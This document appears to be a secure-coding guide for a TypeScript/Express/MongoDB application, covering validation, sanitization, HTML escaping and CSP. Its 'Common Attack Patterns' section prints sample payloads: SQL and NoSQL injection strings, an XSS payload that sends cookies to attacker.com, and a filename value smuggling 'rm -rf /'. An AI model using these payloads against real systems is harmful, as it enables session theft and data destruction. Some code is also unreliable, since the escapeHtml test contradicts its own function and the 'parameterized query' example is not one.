# Input Validation & Sanitization Pattern

## Overview

Input validation and sanitization prevent injection attacks, XSS, and data corruption. This document covers the patterns used throughout the application.

## Validation vs Sanitization

| Process | Purpose | Action |
|---------|---------|--------|
| **Validation** | Check input is correct format | Accept or reject |
| **Sanitization** | Clean invalid/dangerous data | Transform or remove |

**Always validate. Sometimes sanitize.**

## Backend Input Validation

### 1. Express-Validator Setup

**Email validation** (`controllers/auth.ts`):
```typescript
import { body, validationResult } from 'express-validator';

body('email')
  .trim()                    // Remove whitespace
  .toLowerCase()             // Normalize case
  .isEmail()                 // Check valid format
  .normalizeEmail()          // Standardize format
  .withMessage('Valid email required')
```

**Password validation**:
```typescript
body('password')
  .isLength({ min: 12 })    // Length check
  .custom((pwd) => isStrongPassword(pwd))
  .withMessage('Password too weak')
```

**Name validation**:
```typescript
body('name')
  .trim()
  .isLength({ min: 2, max: 100 })
  .matches(/^[a-zA-Z\s'-]+$/)  // Whitelist characters
  .withMessage('Name contains invalid characters')
```

### 2. NoSQL Injection Prevention

**Vulnerable code**:
```typescript
// ❌ UNSAFE
const user = await User.findOne({ email: req.body.email });
// If email is: { $ne: null }, query finds any user!
```

**Protected code** (`middleware/security.ts`):
```typescript
// ✅ SAFE
app.use(sanitizeData);  // Sanitizes with mongo-sanitize

// mongo-sanitize removes $ and . from keys
// { email: { $ne: null } } becomes { email: "{ $ne: null }" }
```

**Implementation**:
```typescript
export const sanitizeData = (req, res, next) => {
  if (req.body) {
    req.body = mongoSanitize(req.body);
  }
  if (req.query) {
    req.query = mongoSanitize(req.query);
  }
  next();
};
```

### 3. HTTP Parameter Pollution

**Attack**: Send duplicate parameters with different values

```
POST /api/action
name=alice&name=bob

// Depending on framework, might use first, last, or array
```

**Prevention** (`middleware/security.ts`):
```typescript
import hpp from 'hpp';

app.use(hpp({
  whitelist: ['sort', 'fields', 'page', 'limit']
}));

// Now duplicate params rejected, except whitelisted ones
```

### 4. Handler with Validation

```typescript
export const register = [
  // Validation rules
  body('email').trim().isEmail(),
  body('password').custom(isStrongPassword),
  body('name').matches(/^[a-zA-Z\s'-]+$/),

  // Handler
  async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) {
      return res.status(400).json({ errors: errors.array() });
    }

    const { email, password, name } = req.body;
    // Validated and sanitized input
  }
];
```

## Frontend Input Validation

### 1. Format Validation

**Email validation** (`utils/security.ts`):
```typescript
export const isValidEmail = (email: string): boolean => {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  return emailRegex.test(email) && email.length <= 254;
};

// Usage
if (!isValidEmail(email)) {
  setError('Invalid email format');
}
```

**URL validation**:
```typescript
export const isValidUrl = (urlString: string): boolean => {
  try {
    new URL(urlString);  // Constructor throws if invalid
    return true;
  } catch {
    return false;
  }
};

// Usage
if (!isValidUrl(userUrl)) {
  setError('Invalid URL');
}
```

**Safe URL check** (prevent javascript: and data: URLs):
```typescript
export const isSafeUrl = (url: string): boolean => {
  try {
    const parsed = new URL(url, window.location.origin);
    const protocol = parsed.protocol;

    // Only allow http and https
    return protocol === 'http:' || protocol === 'https:';
  } catch {
    return false;
  }
};

// Usage
if (!isSafeUrl(userLink)) {
  // Don't open link
}
```

### 2. Real-time Feedback

**Password strength** (`components/RegisterComponent.tsx`):
```typescript
const handlePasswordChange = (value: string) => {
  setPassword(value);
  const { score, feedback } = getPasswordStrength(value);
  
  return (
    <div>
      <ProgressBar value={score} />
      <ul>
        {feedback.map(f => <li key={f}>{f}</li>)}
      </ul>
    </div>
  );
};
```

### 3. Input Constraints

```typescript
<input
  type="email"
  value={email}
  onChange={(e) => setEmail(e.target.value.toLowerCase())}
  maxLength={254}
  required
/>

<input
  type="password"
  value={password}
  onChange={(e) => setPassword(e.target.value)}
  minLength={12}
  required
/>

<input
  type="text"
  value={name}
  onChange={(e) => setName(e.target.value)}
  pattern="^[a-zA-Z\s'-]+$"
  maxLength={100}
  required
/>
```

## Output Encoding (XSS Prevention)

### 1. HTML Entity Encoding

**Vulnerable code**:
```typescript
// ❌ UNSAFE
<div>{userInput}</div>
// If userInput = "<img src=x onerror='alert(1)'>"
// Script executes!
```

**Protected code** (`utils/security.ts`):
```typescript
export const escapeHtml = (text: string): string => {
  const map: Record<string, string> = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;',
    '/': '&#x2F;'
  };
  return text.replace(/[&<>"'\/]/g, (char) => map[char]);
};

// Usage
<div>{escapeHtml(userInput)}</div>
// Now safe to display
```

### 2. Server-side HTML Encoding

```typescript
// Backend before sending
const sanitized = userInput
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;')
  .replace(/"/g, '&quot;')
  .replace(/'/g, '&#039;');

res.json({ comment: sanitized });
```

### 3. Content Security Policy

**Browser enforces** - set by backend:
```typescript
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'"],  // No inline scripts!
      imgSrc: ["'self'", 'data:', 'https:'],
      connectSrc: ["'self'"],
      objectSrc: ["'none'"],   // No plugins
      frameSrc: ["'none'"]     // No iframes
    }
  }
}));
```

## Validation Flow

```
User Input
    ↓
Frontend Validation
  ├─ Format check (email, phone, etc)
  ├─ Length check (min/max)
  ├─ Pattern matching (regex)
  ├─ Type check
  └─ Show error if invalid
    ↓ (if valid)
Send to Backend
    ↓
Backend Validation
  ├─ Repeat all checks
  ├─ Sanitize (remove dangerous chars)
  ├─ Validate business rules
  ├─ Check authorization
  └─ Reject if invalid
    ↓ (if valid)
Process Request
    ↓
Output Encoding
  ├─ Escape HTML
  ├─ Encode for context (JSON, URL, etc)
  └─ Return safely
```

## Common Attack Patterns

### ❌ SQL Injection

**Attack**:
```sql
Username: admin' OR '1'='1
Password: anything

SELECT * FROM users 
WHERE username='admin' OR '1'='1' AND password='anything'
-- Returns all users!
```

**Prevention**: Use parameterized queries
```typescript
// ✅ SAFE with parameterization
const user = await User.findOne({ 
  username: sanitizeInput(username) 
});
```

### ❌ NoSQL Injection

**Attack**:
```javascript
email: { $ne: null }  // Find any user
// { password: { $regex: ".*" } }  // Any password
```

**Prevention**: Sanitize with mongo-sanitize
```typescript
app.use(sanitizeData);  // Removes $ and . from keys
```

### ❌ XSS (Cross-Site Scripting)

**Attack**:
```html
<img src=x onerror="fetch('http://attacker.com/steal?cookie='+document.cookie)">
<iframe src="javascript:alert('xss')"></iframe>
```

**Prevention**: Escape output + CSP headers
```typescript
<div>{escapeHtml(userInput)}</div>
// CSP blocks inline scripts
```

### ❌ Command Injection

**Attack**:
```bash
filename: "; rm -rf /; echo "
```

**Prevention**: Never execute user input with shell
```typescript
// ❌ NEVER DO THIS
child_process.exec(`convert ${filename} ...`);

// ✅ DO THIS
child_process.execFile('convert', [filename, ...]);
```

## Testing Validation

```typescript
describe('Input Validation', () => {
  test('rejects invalid email', () => {
    expect(isValidEmail('invalid')).toBe(false);
    expect(isValidEmail('test@')).toBe(false);
    expect(isValidEmail('test@example.com')).toBe(true);
  });

  test('escapes HTML entities', () => {
    const input = '<img src=x onerror="alert(1)">';
    const output = escapeHtml(input);
    expect(output).toBe('&lt;img src=x onerror=&quot;alert(1)&quot;&gt;');
  });

  test('validates email via backend', async () => {
    const res = await request(app)
      .post('/api/auth/register')
      .send({ email: 'invalid', password: 'TestPass123!' });
    
    expect(res.status).toBe(400);
    expect(res.body.errors).toBeDefined();
  });
});
```

## Checklist

- ✅ Validate all user input on backend
- ✅ Escape output based on context
- ✅ Use allowlist (not blacklist) for validation
- ✅ Sanitize NoSQL queries
- ✅ Prevent parameter pollution
- ✅ Use parameterized queries
- ✅ Encode HTML entities
- ✅ Set CSP headers
- ✅ Provide clear error messages (without leaking info)
- ✅ Log validation failures

## References

- [OWASP Input Validation](https://owasp.org/www-community/attacks/injection)
- [express-validator Documentation](https://express-validator.github.io/docs/)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-601: Open Redirect](https://cwe.mitre.org/data/definitions/601.html)
